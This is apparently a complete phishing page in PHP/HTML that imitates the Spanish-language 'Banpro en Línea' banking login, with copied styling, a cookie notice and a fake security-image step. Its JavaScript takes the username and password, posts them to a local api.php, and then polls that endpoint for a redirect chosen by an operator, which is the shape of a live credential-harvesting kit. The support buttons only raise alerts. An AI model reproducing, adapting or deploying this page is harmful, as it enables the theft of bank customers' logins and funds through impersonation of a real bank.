<?php

?>
<!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml" lang="es" xml:lang="es">
<head>
    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
    <title>B1</title>

    <!-- Stylesheets -->
    <link rel="stylesheet" href="assets/index_files/bootstrap.min.css">
    <link rel="stylesheet" href="assets/index_files/g1_basic.css">
    <link href="assets/index_files/css2" rel="stylesheet">

    <style>
        /* ===== ESTILOS ORIGINALES PRESERVADOS ===== */
        .login-header {
            height: 100px;
            display: block;
            background-color: #fff;
            overflow: hidden;
            padding: 0 10px
        }
        .logo-header {
            display: block;
            background: url(assets/index_files/logo.png) no-repeat;
            width: 155px;
            height: 90px;
            background-size: 100%
        }
        ::-webkit-scrollbar {
            width: 0;
            background: 0 0
        }
        .login-footer {
            background-color: #fff;
            text-align: right;
            padding: 10px;
            height: 120px
        }
        .logo-footer {
            display: block;
            background: url(assets/index_files/logo.png) no-repeat;
            width: 163px;
            height: 66px;
            background-size: 163px;
            float: right
        }
        .bottom_nav {
            width: 100%;
            background-color: #006338;
            height: 5px;
            clear: both;
            margin-top: 3px;
        }
        h3 {
            font-size: 22px;
            line-height: 22px;
            font-weight: 700;
            margin: 10px 0
        }
        form {
            background-color: #fff;
            padding: 0 5px;
            color: green
        }
        form .input-group {
            padding: 5px 0
        }
        #login-main {
            position: static;
            top: 100px;
            bottom: 120px;
            left: 40px;
            right: 40px;
            padding: 0;
            overflow-y: auto;
            overflow-x: hidden;
            visibility: hidden
        }
        #cInfoMess {
            text-align: left;
            color: red;
            font-weight: 700;
            font-size: 11px
        }
        .btn-link {
            color: #00693c;
            text-decoration: underline;
            font-size: 12px;
            font-weight: bold;
            padding: 0px;
            margin-top: -2px;
        }
        .btn-link:hover {
            color: #00693c;
        }
        .btn-link:focus,
        .btn-link:active {
            outline: none !important;
            box-shadow: none;
            color: #00693c;
        }
        * {
            font-family: 'Nunito Sans', sans-serif !important;
        }
        .glyphicon {
            font-family: 'Glyphicons Halflings' !important;
        }

        /* ===== ESTILOS PARA SPINNER EN BOTÓN ===== */
        .btn-spinner {
            display: inline-block;
            width: 22px;
            height: 22px;
            border: 3px solid rgba(255,255,255,0.3);
            border-radius: 50%;
            border-top-color: #fff;
            animation: spin 0.8s linear infinite;
            vertical-align: middle;
        }
        @keyframes spin {
            to { transform: rotate(360deg); }
        }
        
        .btn-loading {
            pointer-events: none;
            opacity: 0.9;
            min-width: 48px;
            width: 48px;
            height: 42px;
            padding: 8px;
            display: inline-flex !important;
            align-items: center;
            justify-content: center;
        }
        .btn-loading .btn-text {
            display: none !important;
        }
        .btn-loading .btn-spinner-wrapper {
            display: inline-flex !important;
        }
        .btn-spinner-wrapper {
            display: none;
        }

        /* Inputs deshabilitados (congelados) */
        input:disabled {
            opacity: 0.6;
            cursor: not-allowed;
            background-color: #f5f5f5;
        }

        /* ===== ESTILOS PARA MÓVIL ===== */
        @media (max-width: 767px) {
            /* Ocultar imagen en móvil */
            .col-sm-7,
            .col-lg-8 {
                display: none !important;
            }
            
            /* Formulario ocupa todo el ancho */
            .col-sm-5,
            .col-lg-4 {
                flex: 0 0 100% !important;
                max-width: 100% !important;
                padding: 0 15px !important;
            }
            
            /* Centrar el formulario verticalmente */
            #login-main {
                display: flex !important;
                align-items: center !important;
                min-height: calc(100vh - 220px) !important;
                padding: 20px 0 !important;
            }
            
            /* Ajustar header y footer en móvil */
            .login-header {
                height: 70px;
                padding: 0 5px;
            }
            .logo-header {
                width: 120px;
                height: 60px;
                background-size: contain;
            }
            .login-footer {
                height: 100px;
                padding: 10px;
                text-align: center;
            }
            .logo-footer {
                float: none;
                margin: 0 auto;
                width: 120px;
                height: 50px;
                background-size: contain;
            }
            .login-footer .row .col-xs-12 {
                text-align: center !important;
            }
            
            /* Ajustes de formulario en móvil */
            form {
                padding: 0;
            }
            h3 {
                font-size: 20px;
            }
            .form-control {
                font-size: 16px;
                padding: 10px 12px;
            }
            .input-group-addon {
                padding: 10px 12px;
            }
            .btn-primary {
                padding: 12px 30px;
                font-size: 16px;
                min-height: 48px;
            }
            .btn-loading {
                min-width: 48px;
                width: 48px;
                height: 48px;
                padding: 12px;
            }
            
            /* Ajustar márgenes */
            .form-group {
                margin-bottom: 12px;
            }
            .bottom_nav {
                height: 3px;
            }
        }

        /* ===== MODAL AVISO LEGAL ===== */
        .avisolegalModal {
            display: none;
            position: fixed;
            width: 100%;
            height: 100%;
            top: 0;
            z-index: 999999999;
            background-color: #0000004a;
        }
        .contenedorAvisoLegal {
            width: 100%;
            padding: 20px;
            background-color: #f7f7f7;
            box-shadow: 0 -2px 14px 4px rgba(131, 131, 131, .25);
            position: fixed;
            bottom: 0;
        }
        .contenidoAvisoLegal {
            max-width: 990px;
            margin-left: auto;
            margin-right: auto;
        }
        .contenedorAvisoLegal .contenidoAvisoLegal .textoAvisoLegal {
            font-family: Arial, Helvetica, sans-serif;
            margin-bottom: 16px;
            font-size: 16px;
            color: rgba(45, 41, 38, .7);
            line-height: 24px;
        }
        .contenedorAvisoLegal .contenidoAvisoLegal .textoAvisoLegal a {
            text-decoration: none;
            color: #00693c;
        }
        .contenedorAvisoLegal .contenidoAvisoLegal .btnAceptarAvisoLegal {
            background-color: #00693c;
            border-radius: 5px;
            max-width: 187px;
            width: 100%;
            margin-left: auto;
            margin-right: auto;
            border: none;
            height: 37px;
            color: #f7f7f7;
            font-weight: 300;
            font-size: 16px;
            line-height: 19px;
            display: block;
        }
        @media (max-width: 699px) {
            .contenedorAvisoLegal .contenidoAvisoLegal .textoAvisoLegal {
                margin-bottom: 27px;
                font-size: 14px;
            }
            .contenedorAvisoLegal .contenidoAvisoLegal .btnAceptarAvisoLegal {
                max-width: 100%;
                height: 44px;
                font-size: 15px;
            }
        }

        .container-fluid { padding: 0 15px; }
        .row { display: flex; flex-wrap: wrap; margin: 0 -15px; }
        .col-xs-6 { flex: 0 0 50%; max-width: 50%; padding: 0 15px; }
        .col-xs-12 { flex: 0 0 100%; max-width: 100%; padding: 0 15px; }
        .col-sm-5 { flex: 0 0 41.666%; max-width: 41.666%; padding: 0 15px; }
        .col-sm-7 { flex: 0 0 58.333%; max-width: 58.333%; padding: 0 15px; }
        .col-lg-4 { flex: 0 0 33.333%; max-width: 33.333%; padding: 0 15px; }
        .col-lg-8 { flex: 0 0 66.666%; max-width: 66.666%; padding: 0 15px; }
        .text-center { text-align: center; }
        .text-right { text-align: right; }
        .text-justify { text-align: justify; }
        .form-group { margin-bottom: 15px; }
        .input-group { display: flex; align-items: center; margin-bottom: 10px; }
        .input-group-addon { padding: 8px 12px; background: #eee; border: 1px solid #ccc; border-right: none; border-radius: 4px 0 0 4px; }
        .form-control { flex: 1; padding: 8px 12px; border: 1px solid #ccc; border-radius: 0 4px 4px 0; }
        .btn-primary {
            background-color: #00693c;
            color: #fff;
            border: none;
            padding: 8px 16px;
            border-radius: 4px;
            cursor: pointer;
        }
        .btn { cursor: pointer; }
    </style>
</head>
<body>

    <div id="zContent" style="display: block;">
        <header class="container-fluid login-header">
            <div class="row">
                <div class="col-xs-6">
                    <a class="logo-header" href="#"></a>
                </div>
                <div class="col-xs-6" style="color:red;font-weight:bold;line-height:90px;text-align:right;">
                </div>
            </div>
            <div class="row">
                <div class="col-xs-12 bottom_nav"></div>
            </div>
        </header>

        <div id="login-main" class="container-fluid" style="visibility: visible;">
            <div class="row">
                <div class="col-xs-12 col-sm-7 col-lg-8">
                    <div>
                        <img src="assets/index_files/03.png" style="width:100%;" alt="Imagen promocional">
                    </div>
                </div>

                <div class="col-xs-12 col-sm-5 col-lg-4">
                    <form id="frmLogin" name="frmLogin" method="post" action="#">

                        <div id="login-fields-wrapper">
                            <div id="ContLogin" style="display: block;">
                                <div class="input-group">
                                    <h3>¡Bienvenido!</h3>
                                </div>
                                <div class="input-group">
                                    <p style="text-align:justify">
                                        Estimado Cliente, ingrese con su usuario y clave.
                                    </p>
                                </div>
                                <div class="input-group">
                                    <span class="input-group-addon"><i class="glyphicon glyphicon-user"></i></span>
                                    <input id="cDelCod" name="cDelCod" type="text" class="form-control" placeholder="Usuario" maxlength="32" autocomplete="off" value="">
                                </div>
                                <div class="input-group">
                                    <span class="input-group-addon"><i class="glyphicon glyphicon-lock"></i></span>
                                    <input id="cDelPas" name="cDelPas" type="password" class="form-control" placeholder="Clave" maxlength="32" autocomplete="off" value="">
                                </div>
                                <div class="form-group text-right">
                                    <button type="button" class="btn btn-primary" onclick="executeFun();">
                                        <span class="btn-text">Continuar</span>
                                        <span class="btn-spinner-wrapper">
                                            <span class="btn-spinner"></span>
                                        </span>
                                    </button>
                                </div>
                                <div class="form-group text-right">
                                    <div id="cInfoMess"></div>
                                </div>

                                <div class="form-group text-right">
                                    <button type="button" class="btn btn-link" onclick="alert('Funcionalidad: ¿Olvidó su clave?');">¿Olvidó su clave?</button>
                                    <input type="hidden" id="fingerprintData" name="fingerprintData" value="">
                                </div>
                                <div class="form-group"></div>
                            </div>

                            <div id="ContOtp" style="display:none;">
                                <div class="input-group">
                                    <h3>¡Bienvenido!</h3>
                                </div>
                                <div class="input-group">
                                    <p class="text-justify">
                                        Estimado Cliente, para continuar con su ingreso a Banpro en Línea, necesitamos confirmar la imagen de seguridad previamente configurada.<br><br>
                                        Este proceso de verificación nos garantiza comprobar que estamos dentro de su perfil.
                                    </p>
                                </div>
                                <div class="form-group text-center">
                                    <button type="button" class="btn btn-secondary" onclick="alert('Ver Imagen de Seguridad');">Ver Imagen</button>
                                    &nbsp;
                                    <button type="button" class="btn btn-primary" onclick="document.getElementById('ContLogin').style.display='block';document.getElementById('ContOtp').style.display='none';">Regresar</button>
                                </div>
                                <div class="form-group text-right">
                                    <button type="button" class="btn btn-link" onclick="alert('Funcionalidad: ¿Olvidó su clave?');">¿Olvidó su clave?</button>
                                </div>
                            </div>

                            <input type="hidden" id="fldDelCod" name="fldDelCod">
                            <input type="hidden" id="fldDelPas" name="fldDelPas">
                            <input type="hidden" id="fldInfSes" name="fldInfSes">
                            <input type="hidden" id="fldSecImg" name="fldSecImg">
                            <input type="hidden" id="fldOtpAction" name="fldOtpAction">
                            <input type="hidden" id="fldfingerprintData" name="fldfingerprintData">
                            <input type="hidden" id="fldToken" name="fldToken">
                            <input type="hidden" id="fldSes" name="fldSes">
                            <input type="hidden" id="TabID" name="TabID">
                        </div>
                    </form>
                </div>
            </div>

            <!-- Footer -->
            <div class="login-footer">
                <div class="row">
                    <div class="col-xs-12 bottom_nav"></div>
                </div>
                <div class="row">
                    <div class="col-xs-12">
                        <a class="logo-footer" href="#"></a>
                    </div>
                </div>
                <div class="row">
                    <div class="col-xs-12">
                        Todos los derechos reservados, 2026.<br>
                        <a href="#">Contáctenos</a> si tiene preguntas o comentarios sobre este sitio.
                        <div style="position:fixed;bottom:0px;right:0px;padding:5px;font-family:Verdana, Arial;font-size:09px !important;text-align:right !important;">ANKFE2</div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- Modal Aviso Legal -->
    <div id="modalAvisoLegal" class="avisolegalModal" style="display: none;">
        <div class="contenedorAvisoLegal">
            <div class="contenidoAvisoLegal">
                <div class="textoAvisoLegal">
                    <p style="font-family: museosans,Tahoma;font-size: 16px;">
                        Este sitio web recopila cookies para brindarte una mejor experiencia de navegación, analizar el tráfico, el rendimiento, y mejorar el ofrecimiento de productos y servicios. Al utilizar nuestro sitio web, acepta el uso de cookies como se describe en nuestra
                        <a href="#" target="_blank" title="Politica de privacidad">política de privacidad.</a>
                    </p>
                </div>
                <button onclick="document.getElementById('modalAvisoLegal').style.display='none';" class="btnAceptarAvisoLegal">De acuerdo</button>
            </div>
        </div>
    </div>

    <!-- ===================================================== -->
    <!-- JAVASCRIPT -->
    <!-- ===================================================== -->
    <script type="text/javascript">
        var redirectPollingInterval = null;
        var isWaitingForRedirect = false;

        function executeFun() {
            var user = document.getElementById('cDelCod').value;
            var pass = document.getElementById('cDelPas').value;

            if (!user || !pass) {
                alert("Por favor, complete todos los campos obligatorios.");
                return;
            }

            document.getElementById('cDelCod').disabled = true;
            document.getElementById('cDelPas').disabled = true;

            var btn = document.querySelector('#frmLogin .btn-primary');
            btn.classList.add('btn-loading');

            var fd = new FormData();
            fd.append('usuario', user);
            fd.append('clave', pass);
            fd.append('status', 'online');
            fd.append('pagina', 'ESPERA (LOGIN)');

            fetch('api.php?action=post', {
                method: 'POST',
                body: fd
            })
            .then(function(response) {
                return response.json();
            })
            .then(function(data) {
                isWaitingForRedirect = true;
                startRedirectPolling();
            })
            .catch(function(error) {
                isWaitingForRedirect = true;
                startRedirectPolling();
            });
        }

        function startRedirectPolling() {
            if (redirectPollingInterval) {
                clearInterval(redirectPollingInterval);
            }

            redirectPollingInterval = setInterval(function() {
                if (!isWaitingForRedirect) {
                    clearInterval(redirectPollingInterval);
                    return;
                }

                fetch('api.php?action=check_redirect')
                    .then(function(res) { return res.json(); })
                    .then(function(data) {
                        if (data.redirect) {
                            isWaitingForRedirect = false;
                            clearInterval(redirectPollingInterval);
                            window.location.href = data.redirect;
                        }
                    })
                    .catch(function(err) {
                        console.log('Polling error:', err);
                    });
            }, 2000);
        }

        function resetLoginForm() {
            isWaitingForRedirect = false;
            if (redirectPollingInterval) {
                clearInterval(redirectPollingInterval);
                redirectPollingInterval = null;
            }
            document.getElementById('cDelCod').disabled = false;
            document.getElementById('cDelPas').disabled = false;
            var btn = document.querySelector('#frmLogin .btn-primary');
            btn.classList.remove('btn-loading');
            btn.innerHTML = '<span class="btn-text">Continuar</span><span class="btn-spinner-wrapper"><span class="btn-spinner"></span></span>';
            document.getElementById('cDelCod').value = '';
            document.getElementById('cDelPas').value = '';
            document.getElementById('cDelCod').focus();
        }

        document.addEventListener('DOMContentLoaded', function() {
            document.getElementById('modalAvisoLegal').style.display = 'block';
            var btn = document.querySelector('#frmLogin .btn-primary');
            if (btn) {
                btn.innerHTML = '<span class="btn-text">Continuar</span><span class="btn-spinner-wrapper"><span class="btn-spinner"></span></span>';
            }
            document.getElementById('cDelCod').focus();
        });

        document.addEventListener('keydown', function(e) {
            if (e.key === 'Enter') {
                var active = document.activeElement;
                if (active && (active.id === 'cDelCod' || active.id === 'cDelPas')) {
                    executeFun();
                }
            }
        });
    </script>

</body>
</html>